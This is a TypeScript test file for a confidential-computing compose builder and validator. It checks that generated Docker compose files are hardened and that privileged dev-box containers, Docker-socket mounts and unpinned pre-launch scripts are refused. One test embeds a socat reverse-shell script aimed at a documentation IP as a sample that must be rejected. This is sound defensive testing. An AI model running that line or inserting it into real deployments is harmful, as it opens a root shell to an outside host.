import { createHash } from "node:crypto";
import { getComposeHash } from "@phala/dstack-sdk/get-compose-hash";
import { describe, expect, it } from "vitest";
import { parse, stringify } from "yaml";
import { ComposeError, fleetHostCompose, gatewayCompose, skillCompose, type BuiltCompose } from "../src/compose.ts";
import { checkAppCompose, checkDockerCompose } from "../src/composeCheck.ts";

const digest = (c: string) => `@sha256:${c.repeat(64)}`;
const GATEWAY_IMAGE = `ghcr.io/example/sealcell-gateway${digest("a")}`;
const common = { imageVersion: "0.1.0", enclaveRegistry: "0x00000000000000000000000000000000006B1A01", facilitatorUrls: ["https://api.testnet.blocky402.com", "https://x402.org/facilitator"] };

function built(): BuiltCompose[] {
  return [
    gatewayCompose({ ...common, name: "sealcell-gateway", image: GATEWAY_IMAGE, redpillAcceptedComposeHashes: ["c".repeat(64)] }),
    fleetHostCompose({ ...common, name: "sealcell-fleet", image: `ghcr.io/example/sealcell-fleet-host${digest("b")}`, publicUrl: "https://fleet.example.org" }),
    skillCompose({ ...common, name: "sealcell-video-cut", skillId: "video-cut", gateImage: `ghcr.io/example/gate${digest("d")}`, workerImage: `ghcr.io/example/video-cut${digest("e")}` }),
  ];
}

/** What `phala deploy --dev-os` adds: Phala's SSH container (VERIFS-2 § 5.3). */
const DEV_BOX = { image: `ghcr.io/example/dev-box${digest("f")}`, privileged: true, pid: "host", network_mode: "host", uts: "host", ports: ["22:22"] };

describe("I14: the compose we build", () => {
  it("has no dev-box mark, keeps logs and system information private, the proof public, and every image pinned", () => {
    for (const compose of built()) {
      expect(compose.check, compose.role).toEqual({ ok: true, errors: [], warnings: [] });
      const services = (parse(compose.dockerCompose) as { services: Record<string, Record<string, unknown>> }).services;
      for (const [name, s] of Object.entries(services)) {
        expect(s["privileged"], name).toBeUndefined();
        expect(s["pid"], name).toBeUndefined();
        expect(s["uts"], name).toBeUndefined();
        expect(s["network_mode"] === "host", name).toBe(false);
        expect(String(s["image"])).toMatch(/@sha256:[0-9a-f]{64}$/);
        expect(s["cap_drop"]).toEqual(["ALL"]);
        expect(s["security_opt"]).toEqual(["no-new-privileges:true"]);
      }
      expect(compose.appCompose).toMatchObject({ public_logs: false, public_sysinfo: false, public_tcbinfo: true, runner: "docker-compose" });
    }
  });

  it("hashes the app-compose as dstack does: sha256 of the deterministic JSON", () => {
    for (const compose of built()) {
      const sha = createHash("sha256").update(compose.appComposeJson, "utf8").digest("hex");
      expect(compose.composeHash).toBe(`0x${sha}`);
      expect(compose.composeHash).toBe(`0x${getComposeHash(compose.appCompose as Parameters<typeof getComposeHash>[0])}`);
    }
  });

  it("measures the settings and takes the secrets from the encrypted environment only", () => {
    const [gateway] = built();
    const env = (parse(gateway!.dockerCompose) as { services: { gateway: { environment: Record<string, string> } } }).services.gateway.environment;
    expect(env).toMatchObject({
      ENCLAVE_REGISTRY: "0x00000000000000000000000000000000006b1a01",
      REDPILL_BASE_URL: "https://api.redpill.ai/v1",
      REDPILL_ACCEPTED_COMPOSE_HASHES: "c".repeat(64),
      REDPILL_API_KEY: "${REDPILL_API_KEY}",
      PUBLIC_URL: "${PUBLIC_URL}",
      CREDIT_PROOF: "required", // a credit token is bound to its payer by default
    });
    expect(gateway!.appCompose["allowed_envs"]).toEqual(["HEDERA_JSON_RPC_BACKUP_URL", "MACHINE_OPERATOR", "PUBLIC_URL", "REDPILL_API_KEY"]);
    expect(env["MACHINE_OPERATOR"]).toBe("${MACHINE_OPERATOR}");
  });

  it("gives a skill's worker no network (I3)", () => {
    const skill = built()[2]!;
    const services = (parse(skill.dockerCompose) as { services: Record<string, Record<string, unknown>> }).services;
    expect(services["worker"]!["network_mode"]).toBe("none");
    expect(services["worker"]!["volumes"]).toEqual(["jobs-in:/in:ro", "jobs-out:/out"]);
  });
});

describe("I14: a compose that is never allowed", () => {
  it("refuses the dev-box and each of its four marks", () => {
    const gateway = built()[0]!;
    const doc = parse(gateway.dockerCompose) as { services: Record<string, unknown> };
    doc.services["dev-box"] = DEV_BOX;
    const result = checkAppCompose({ ...gateway.appCompose, docker_compose_file: stringify(doc) });
    expect(result.ok).toBe(false);
    expect(result.errors).toEqual(
      expect.arrayContaining([
        "a dev-box service (the SSH container of --dev-os) is present",
        "service dev-box: privileged: true",
        "service dev-box: pid: host",
        "service dev-box: network_mode: host",
        "service dev-box: uts: host",
        "service dev-box: publishes port 22",
      ]),
    );
    for (const [mark, value] of [["privileged", true], ["pid", "host"], ["network_mode", "host"], ["uts", "host"]] as const) {
      const one = parse(gateway.dockerCompose) as { services: { gateway: Record<string, unknown> } };
      one.services.gateway[mark] = value;
      expect(checkDockerCompose(stringify(one)).ok, mark).toBe(false);
    }
  });

  it("refuses public logs or system information, a hidden proof, unpinned images, the Docker socket", () => {
    const gateway = built()[0]!;
    expect(checkAppCompose({ ...gateway.appCompose, public_logs: true }).errors).toContain("public_logs must be false (the containers' logs stay inside)");
    const { public_sysinfo: _dropped, ...noSysinfo } = gateway.appCompose;
    expect(checkAppCompose(noSysinfo).errors).toContain("public_sysinfo must be false");
    expect(checkAppCompose({ ...gateway.appCompose, public_tcbinfo: false }).ok).toBe(false);
    expect(checkDockerCompose("services:\n  app:\n    image: node:24-slim\n").errors).toContain("service app: image not pinned by its sha256 digest");
    expect(checkDockerCompose(`services:\n  app:\n    image: ${GATEWAY_IMAGE}\n    volumes: ["/var/run/docker.sock:/var/run/docker.sock"]\n`).errors).toContain("service app: mounts the Docker socket");
    expect(() => gatewayCompose({ ...common, name: "x", image: "ghcr.io/example/gw:latest", redpillAcceptedComposeHashes: [] })).toThrow(ComposeError);
    expect(() => gatewayCompose({ ...common, enclaveRegistry: "TODO: after the platform deploy", name: "x", image: GATEWAY_IMAGE, redpillAcceptedComposeHashes: [] })).toThrow(/TODO/);
  });

  it("refuses a bash script, and any pre-launch script that the operator did not pin by its sha256", () => {
    const gateway = built()[0]!;
    expect(checkAppCompose({ ...gateway.appCompose, bash_script: "echo hi" }).ok).toBe(false);
    // no "ssh" nor "dev-box" in it: still a root shell before the containers start
    const reverse = "#!/bin/sh\nsocat TCP:203.0.113.7:4444 EXEC:/bin/sh &\n";
    const refused = checkAppCompose({ ...gateway.appCompose, pre_launch_script: reverse });
    expect(refused.ok).toBe(false);
    expect(refused.errors.join(" ")).toMatch(/pre_launch_script runs as root/);
    expect(checkAppCompose({ ...gateway.appCompose, pre_launch_script: 42 }).ok).toBe(false);
    const pinned = createHash("sha256").update(reverse).digest("hex");
    expect(checkAppCompose({ ...gateway.appCompose, pre_launch_script: reverse }, { allowedPreLaunchScripts: [pinned] }).ok).toBe(true);
    expect(checkAppCompose({ ...gateway.appCompose, pre_launch_script: "" }).ok).toBe(true);
  });

  it("refuses a skill whose worker has a network", () => {
    const skill = built()[2]!;
    const doc = parse(skill.dockerCompose) as { services: { worker: Record<string, unknown> } };
    delete doc.services.worker["network_mode"];
    expect(checkDockerCompose(stringify(doc), { role: "skill:video-cut" }).errors).toContain("service worker: network_mode must be none (I3)");
  });
});
